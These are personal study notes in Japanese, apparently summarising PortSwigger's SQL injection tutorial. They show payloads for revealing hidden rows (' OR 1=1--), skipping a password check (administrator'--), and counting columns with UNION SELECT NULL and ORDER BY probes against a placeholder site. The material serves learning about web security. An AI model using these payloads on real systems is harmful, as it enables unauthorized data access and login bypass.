# サイト

https://portswigger.net/web-security/sql-injection

## Retrieving hidden data

URLのパラメータを工夫して、
サーバ側で実行されるSQLに細工すると、通常では見えないデータが見えることがある。

通常のリクエストで実行されるSQL
```https://insecure-website.com/products?category=Gifts```
->
```SELECT * FROM products WHERE category = 'Gifts' AND released = 1```

```'```と```--```	を上手くつかうと、常に成立する条件式にできる。

```https://insecure-website.com/products?category=Gifts'+OR+1=1--```
->
```SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1```

## Subverting application logic

SQL Injection でパスワード判定を読み飛ばすことができる。

通常のログイン
```SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'```

SQLIを使うと、
```
User: administrator'--
Pass: tekitou
```
->
```SELECT * FROM users WHERE username = 'administrator'--' AND password = tekitou'```

## SQL Injection Uniton Attack

unionを使うことで、クエリーに対するレスポンスのタプル数を調べることができる。

unionは下記のように２つのselect文を結合することができるが、
それぞれのselect文のレスポンスに含まれるタプル数が一致してなければエラーとなる。
また、それぞれのレスポンスの型も一致している必要がある。
```SELECT a, b FROM table1 UNION SELECT c, d FROM table2```

SQLiで下記のようにNULLと比較していき、
エラーが発生しない場合のNULLの個数がレスポンスのタプル数となる。
```
' UNION SELECT NULL--  
' UNION SELECT NULL,NULL--  
' UNION SELECT NULL,NULL,NULL--

こっちでも良い
' ORDER BY 1--  
' ORDER BY 2--  
' ORDER BY 3--
```



